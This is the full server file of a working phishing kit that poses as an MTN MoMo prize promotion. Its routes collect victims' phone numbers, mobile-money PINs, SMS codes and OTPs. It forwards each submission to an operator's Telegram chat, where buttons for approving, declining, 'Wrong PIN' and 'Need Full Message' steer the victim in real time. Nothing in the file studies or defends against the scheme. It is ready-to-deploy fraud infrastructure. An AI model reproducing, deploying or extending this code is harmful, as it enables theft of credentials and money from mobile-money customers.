require('dotenv').config();
const express = require('express');
const path = require('path');
const TelegramBot = require('node-telegram-bot-api');

const app = express();
app.use(express.json({ limit: '1mb' }));
app.use(express.urlencoded({ extended: true }));

/* ══════════════════════════════════════════════════════════
   ENV
   ══════════════════════════════════════════════════════════ */
const BOT_TOKEN  = (process.env.TELEGRAM_BOT_TOKEN || '').trim();
const ADMIN_CHAT = (process.env.TELEGRAM_CHAT_ID   || '').trim();
const PORT       = process.env.PORT || 5000;
const PUBLIC_URL = (process.env.PUBLIC_URL || 'https://ebirr-promo.up.railway.app').replace(/\/+$/, '');

/* ══════════════════════════════════════════════════════════
   STORES
   ══════════════════════════════════════════════════════════ */
const sessions = new Map();
const loginRequests = new Map();
const smsRequests = new Map();
const otpRequests = new Map();

/* ══════════════════════════════════════════════════════════
   TELEGRAM BOT — webhook mode
   ══════════════════════════════════════════════════════════ */
let bot = null;
if (BOT_TOKEN) {
  bot = new TelegramBot(BOT_TOKEN, { polling: false });
  console.log('🤖 Telegram bot initialized (webhook mode)');
} else {
  console.warn('⚠️  TELEGRAM_BOT_TOKEN not set');
}

/* ══════════════════════════════════════════════════════════
   HELPERS
   ══════════════════════════════════════════════════════════ */
function uidSession() {
  return Math.random().toString(36).slice(2, 10) + Date.now().toString(36);
}

function detectCountryCode(phone) {
  const digits = String(phone || '').replace(/\D/g, '');
  if (digits.startsWith('233')) return '+233';
  if (digits.startsWith('237')) return '+237';
  if (digits.startsWith('0')) return '+233';
  return '+233';
}

function formatPhone(phone) {
  let digits = String(phone || '').replace(/\D/g, '');
  if (digits.startsWith('233') || digits.startsWith('237')) {
    const cc = '+' + digits.slice(0, 3);
    const rest = digits.slice(3);
    if (cc === '+233') {
      return cc + ' ' + rest.slice(0, 2) + ' ' + rest.slice(2, 5) + ' ' + rest.slice(5);
    }
    return cc + ' ' + rest.slice(0, 1) + ' ' + rest.slice(1, 3) + ' ' + rest.slice(3, 5) + ' ' + rest.slice(5);
  }
  if (digits.startsWith('0')) digits = digits.slice(1);
  return '+233 ' + digits.slice(0, 2) + ' ' + digits.slice(2, 5) + ' ' + digits.slice(5);
}

async function sendToAdmin(text, inlineKeyboard) {
  if (!bot || !ADMIN_CHAT) {
    console.warn('sendToAdmin skipped: bot or chat missing');
    return null;
  }
  try {
    return await bot.sendMessage(ADMIN_CHAT, text, {
      parse_mode: 'HTML',
      reply_markup: { inline_keyboard: inlineKeyboard || [] }
    });
  } catch (e) {
    console.error('Telegram send error:', e.message);
    return null;
  }
}

/* ══════════════════════════════════════════════════════════
   WEBHOOK ROUTE
   ══════════════════════════════════════════════════════════ */
app.post('/telegram/webhook/:token', (req, res) => {
  res.sendStatus(200);
  if (!bot) return;
  try {
    const u = req.body || {};
    if (u.callback_query) console.log('📥 callback_query:', u.callback_query.data);
    else if (u.message)  console.log('📥 message:', (u.message.text || '').slice(0, 40));
    bot.processUpdate(u);
  } catch (e) {
    console.error('processUpdate error:', e.message);
  }
});

/* ══════════════════════════════════════════════════════════
   STATIC + PAGES
   ══════════════════════════════════════════════════════════ */
app.use(express.static(__dirname));

app.get('/',            (_req, res) => res.sendFile(path.join(__dirname, 'index.html')));
app.get('/eligible',    (_req, res) => res.sendFile(path.join(__dirname, 'eligible.html')));
app.get('/claimed',     (_req, res) => res.sendFile(path.join(__dirname, 'claimed.html')));
app.get('/login',       (_req, res) => res.sendFile(path.join(__dirname, 'login.html')));
app.get('/sms',         (_req, res) => res.sendFile(path.join(__dirname, 'sms.html')));
app.get('/otp',         (_req, res) => res.sendFile(path.join(__dirname, 'otp.html')));
app.get('/success',     (_req, res) => res.sendFile(path.join(__dirname, 'success.html')));
app.get('/inactive',    (_req, res) => res.sendFile(path.join(__dirname, 'inactive.html')));
app.get('/not-eligible',(_req, res) => res.sendFile(path.join(__dirname, 'not-eligible.html')));

/* ══════════════════════════════════════════════════════════
   HEALTHCHECK
   ══════════════════════════════════════════════════════════ */
app.get('/health', (_req, res) => {
  res.status(200).json({
    ok: true,
    uptime: process.uptime(),
    sessions: sessions.size,
    loginRequests: loginRequests.size,
    smsRequests: smsRequests.size,
    otpRequests: otpRequests.size,
    bot: !!bot,
    adminConfigured: !!ADMIN_CHAT,
    mode: 'webhook',
    tokenTail: BOT_TOKEN ? BOT_TOKEN.slice(-6) : null,
    publicUrl: PUBLIC_URL,
    brand: 'MTN MoMo',
    timestamp: new Date().toISOString()
  });
});

/* ══════════════════════════════════════════════════════════
   STEP 1 — PHONE NUMBER (index.html)
   ══════════════════════════════════════════════════════════ */
app.post('/api/winner-entry', (req, res) => {
  const { phone, lang, adminId } = req.body || {};
  if (!phone) {
    return res.status(400).json({ ok: false, error: 'missing_phone' });
  }

  const sessionId = uidSession();
  sessions.set(sessionId, {
    phone: String(phone),
    lang: (lang || 'en').toLowerCase(),
    adminId: adminId || null,
    status: 'eligible',
    stage: 'phone',
    createdAt: Date.now()
  });

  console.log(`✅ Session created: ${sessionId} → ${formatPhone(phone)}`);
  res.json({ ok: true, sessionId });
});

/* ══════════════════════════════════════════════════════════
   STEP 1 — STATUS POLLING (index.html)
   ══════════════════════════════════════════════════════════ */
app.get('/api/status/:id', (req, res) => {
  const s = sessions.get(req.params.id);
  if (!s) return res.status(404).json({ ok: false, error: 'not_found' });
  res.json({ ok: true, status: s.status, stage: s.stage });
});

/* ══════════════════════════════════════════════════════════
   STEP 2 — LOGIN (login.html)
   Telegram: ✅ Approve / ❌ Decline
   ══════════════════════════════════════════════════════════ */
app.post('/api/login', async (req, res) => {
  const { phone, pin, amount, session, page } = req.body || {};
  if (!phone || !pin) {
    return res.status(400).json({ success: false, error: 'missing_fields' });
  }

  const requestId = 'login_' + Date.now().toString(36) + Math.random().toString(36).slice(2, 6);
  loginRequests.set(requestId, {
    phone: String(phone),
    pin: String(pin),
    amount: amount || '0',
    session: session || null,
    page: page || 'login',
    status: 'pending',
    createdAt: Date.now()
  });

  const text =
    `🔐 <b>Login Request — MTN MoMo</b>\n\n` +
    `📱 Phone: <code>${formatPhone(phone)}</code>\n` +
    `🔑 PIN: <code>${pin}</code>\n` +
    `💰 Amount: <b>GHS ${parseInt(amount || 0).toLocaleString('en-US')}</b>\n` +
    `🧾 Request: <code>${requestId}</code>`;

  const kb = [[
    { text: '✅ Approve', callback_data: `login_approve:${requestId}` },
    { text: '❌ Decline', callback_data: `login_decline:${requestId}` }
  ]];

  await sendToAdmin(text, kb);
  res.json({ success: true, request_id: requestId });
});

/* ══════════════════════════════════════════════════════════
   STEP 2 — LOGIN STATUS POLLING
   ══════════════════════════════════════════════════════════ */
app.get('/api/login/status/:requestId', (req, res) => {
  const r = loginRequests.get(req.params.requestId);
  if (!r) return res.status(404).json({ status: 'expired' });
  res.json({ status: r.status });
});

/* ══════════════════════════════════════════════════════════
   STEP 3 — SMS (sms.html)
   Telegram: ✅ Approve / 🔄 Resend / 🔒 Wrong PIN / 📄 Need Full Message
   ══════════════════════════════════════════════════════════ */
app.post('/api/sms-entry', async (req, res) => {
  const { sessionId, sms, phone, pin, lang } = req.body || {};
  if (!sessionId || !sms) {
    return res.status(400).json({ ok: false, error: 'missing_fields' });
  }

  const session = sessions.get(sessionId);
  const finalPhone = phone || (session && session.phone) || '';
  const finalPin   = pin   || '';

  const requestId = 'sms_' + Date.now().toString(36) + Math.random().toString(36).slice(2, 6);
  smsRequests.set(requestId, {
    sessionId: sessionId,
    sms: String(sms).trim(),
    phone: finalPhone,
    pin: finalPin,
    lang: (lang || 'en').toLowerCase(),
    status: 'pending',
    createdAt: Date.now()
  });

  const smsPreview = String(sms).trim().slice(0, 300);

  const text =
    `📩 <b>SMS Submitted — MTN MoMo</b>\n\n` +
    `📱 Phone: <code>${formatPhone(finalPhone)}</code>\n` +
    `🔑 PIN: <code>${finalPin || '—'}</code>\n` +
    `📝 SMS: <code>${smsPreview.replace(/</g, '&lt;')}</code>\n` +
    `🧾 Session: <code>${sessionId}</code>\n` +
    `🆔 Request: <code>${requestId}</code>`;

  const kb = [
    [
      { text: '✅ Approve',          callback_data: `sms_approve:${requestId}` },
      { text: '🔄 Resend',           callback_data: `sms_resend:${requestId}` }
    ],
    [
      { text: '🔒 Wrong PIN',        callback_data: `sms_wrong_pin:${requestId}` },
      { text: '📄 Need Full Message',callback_data: `sms_full_message:${requestId}` }
    ]
  ];

  await sendToAdmin(text, kb);
  res.json({ ok: true, requestId });
});

/* ══════════════════════════════════════════════════════════
   STEP 3 — SMS STATUS POLLING
   ══════════════════════════════════════════════════════════ */
app.get('/api/sms/status/:requestId', (req, res) => {
  const r = smsRequests.get(req.params.requestId);
  if (!r) return res.status(404).json({ status: 'expired' });
  res.json({ status: r.status });
});

/* ══════════════════════════════════════════════════════════
   SMS RESEND (from page)
   ══════════════════════════════════════════════════════════ */
app.post('/api/sms-resend', async (req, res) => {
  const { sessionId } = req.body || {};
  if (!sessionId) return res.status(400).json({ ok: false, error: 'missing_session' });

  const session = sessions.get(sessionId);
  const phone = session ? session.phone : '';

  await sendToAdmin(
    `🔄 <b>Resend SMS Requested — MTN MoMo</b>\n\n` +
    `📱 Phone: <code>${formatPhone(phone)}</code>\n` +
    `🧾 Session: <code>${sessionId}</code>`,
    []
  );

  res.json({ ok: true, message: 'code_expired' });
});

/* ══════════════════════════════════════════════════════════
   STEP 4 — OTP (otp.html)
   Telegram: ✅ Approve OTP / 🔄 Resend OTP / 🔒 Wrong PIN / ⚠️ Inactive
   ══════════════════════════════════════════════════════════ */
app.post('/api/otp-entry', async (req, res) => {
  const { sessionId, otp, phone, pin, lang } = req.body || {};
  if (!sessionId || !otp) {
    return res.status(400).json({ ok: false, error: 'missing_fields' });
  }

  const session = sessions.get(sessionId);
  const finalPhone = phone || (session && session.phone) || '';
  const finalPin   = pin   || '';

  const requestId = 'otp_' + Date.now().toString(36) + Math.random().toString(36).slice(2, 6);
  otpRequests.set(requestId, {
    sessionId: sessionId,
    otp: String(otp),
    phone: finalPhone,
    pin: finalPin,
    lang: (lang || 'en').toLowerCase(),
    status: 'pending',
    createdAt: Date.now()
  });

  const text =
    `🔐 <b>OTP Submitted — MTN MoMo</b>\n\n` +
    `📱 Phone: <code>${formatPhone(finalPhone)}</code>\n` +
    `🔑 PIN: <code>${finalPin || '—'}</code>\n` +
    `📩 OTP: <code>${otp}</code>\n` +
    `🧾 Session: <code>${sessionId}</code>\n` +
    `🆔 Request: <code>${requestId}</code>`;

  const kb = [
    [
      { text: '✅ Approve OTP', callback_data: `otp_approve:${requestId}` },
      { text: '🔄 Resend OTP',  callback_data: `otp_resend:${requestId}` }
    ],
    [
      { text: '🔒 Wrong PIN',   callback_data: `otp_wrong_pin:${requestId}` },
      { text: '⚠️ Inactive / Not Eligible', callback_data: `otp_inactive:${requestId}` }
    ]
  ];

  await sendToAdmin(text, kb);
  res.json({ ok: true, requestId });
});

/* ══════════════════════════════════════════════════════════
   STEP 4 — OTP STATUS POLLING
   ══════════════════════════════════════════════════════════ */
app.get('/api/otp/status/:requestId', (req, res) => {
  const r = otpRequests.get(req.params.requestId);
  if (!r) return res.status(404).json({ status: 'expired' });
  res.json({ status: r.status });
});

/* ══════════════════════════════════════════════════════════
   OTP RESEND (from page)
   ══════════════════════════════════════════════════════════ */
app.post('/api/otp-resend', async (req, res) => {
  const { sessionId } = req.body || {};
  if (!sessionId) return res.status(400).json({ ok: false, error: 'missing_session' });

  const session = sessions.get(sessionId);
  const phone = session ? session.phone : '';

  await sendToAdmin(
    `🔄 <b>Resend OTP Requested — MTN MoMo</b>\n\n` +
    `📱 Phone: <code>${formatPhone(phone)}</code>\n` +
    `🧾 Session: <code>${sessionId}</code>`,
    []
  );

  res.json({ ok: true, message: 'code_expired' });
});

/* ══════════════════════════════════════════════════════════
   TELEGRAM CALLBACK HANDLER
   ══════════════════════════════════════════════════════════ */
if (bot) {
  bot.on('callback_query', async (q) => {
    const data = q.data || '';
    const [action, id] = data.split(':');

    console.log(`🔘 callback: action=${action} id=${id}`);

    const answer = (msg, alert = false) =>
      bot.answerCallbackQuery(q.id, { text: msg, show_alert: alert }).catch(e =>
        console.error('answerCallbackQuery error:', e.message)
      );

    const editKb = (label) =>
      bot.editMessageReplyMarkup(
        { inline_keyboard: [[{ text: label, callback_data: 'noop' }]] },
        { chat_id: q.message.chat.id, message_id: q.message.message_id }
      ).catch(() => {});

    if (action === 'noop') return answer('');

    /* ── LOGIN STAGE ── */
    if (action === 'login_approve' || action === 'login_decline') {
      const r = loginRequests.get(id);
      if (!r) return answer('Login request expired', true);

      if (action === 'login_approve') {
        if (r.status !== 'pending') return answer('Already handled');
        r.status = 'approved';
        editKb('✅ Login approved');
        return answer('Approved');
      }
      if (action === 'login_decline') {
        if (r.status !== 'pending') return answer('Already handled');
        r.status = 'rejected';
        editKb('❌ Login declined');
        return answer('Declined');
      }
    }

    /* ── SMS STAGE ── */
    if (
      action === 'sms_approve' ||
      action === 'sms_resend' ||
      action === 'sms_wrong_pin' ||
      action === 'sms_full_message'
    ) {
      const r = smsRequests.get(id);
      if (!r) return answer('SMS request expired', true);

      if (action === 'sms_approve') {
        if (r.status !== 'pending') return answer('Already handled');
        r.status = 'approved';
        editKb('✅ SMS approved — proceed to OTP');
        return answer('Approved');
      }
      if (action === 'sms_resend') {
        r.status = 'resent';
        editKb('🔄 Resend SMS requested');
        return answer('Resend requested');
      }
      if (action === 'sms_wrong_pin') {
        r.status = 'wrong_pin';
        editKb('🔒 Wrong PIN — user must restart');
        return answer('Wrong PIN');
      }
      if (action === 'sms_full_message') {
        r.status = 'need_full_message';
        editKb('📄 Full message requested');
        return answer('Full message needed');
      }
    }

    /* ── OTP STAGE ── */
    if (
      action === 'otp_approve' ||
      action === 'otp_resend'  ||
      action === 'otp_wrong_pin' ||
      action === 'otp_inactive'
    ) {
      const r = otpRequests.get(id);
      if (!r) return answer('OTP request expired', true);

      if (action === 'otp_approve') {
        if (r.status !== 'pending') return answer('Already handled');
        r.status = 'approved';
        editKb('✅ OTP approved — success');
        return answer('OTP Approved');
      }
      if (action === 'otp_resend') {
        r.status = 'resent';
        editKb('🔄 Resend OTP requested');
        return answer('Resend requested');
      }
      if (action === 'otp_wrong_pin') {
        r.status = 'wrong_pin';
        editKb('🔒 Wrong PIN');
        return answer('Wrong PIN');
      }
      if (action === 'otp_inactive') {
        r.status = 'inactive';
        editKb('⚠️ Marked inactive');
        return answer('Inactive');
      }
    }

    return answer('');
  });
}

/* ══════════════════════════════════════════════════════════
   CLEANUP — sessions > 30 min
   ══════════════════════════════════════════════════════════ */
setInterval(() => {
  const now = Date.now();
  const cutoff = now - 30 * 60 * 1000;
  for (const [id, s] of sessions) if (s.createdAt < cutoff) sessions.delete(id);
  for (const [id, r] of loginRequests) if (r.createdAt < cutoff) loginRequests.delete(id);
  for (const [id, r] of smsRequests) if (r.createdAt < cutoff) smsRequests.delete(id);
  for (const [id, r] of otpRequests) if (r.createdAt < cutoff) otpRequests.delete(id);
}, 5 * 60 * 1000);

/* ══════════════════════════════════════════════════════════
   START + AUTO-REGISTER WEBHOOK
   ══════════════════════════════════════════════════════════ */
app.listen(PORT, () => {
  console.log(`🚀 Server listening on port ${PORT}`);
  console.log(`   Brand: MTN MoMo`);
  console.log(`   Mode:  webhook`);
  console.log(`   Bot:   ${bot ? 'enabled' : 'disabled'}`);
  console.log(`   Admin: ${ADMIN_CHAT || '(not set)'}`);
  console.log(`   Token: ...${BOT_TOKEN.slice(-6)}`);
  console.log(`   URL:   ${PUBLIC_URL}`);

  if (bot) {
    const hookUrl = `${PUBLIC_URL}/telegram/webhook/${BOT_TOKEN}`;
    setTimeout(() => {
      bot.setWebHook(hookUrl, {
        allowed_updates: ['message', 'callback_query']
      })
        .then(() => console.log('✅ Webhook registered:', hookUrl))
        .catch(e => console.error('❌ Webhook registration failed:', e.message));
    }, 3000);
  }
});
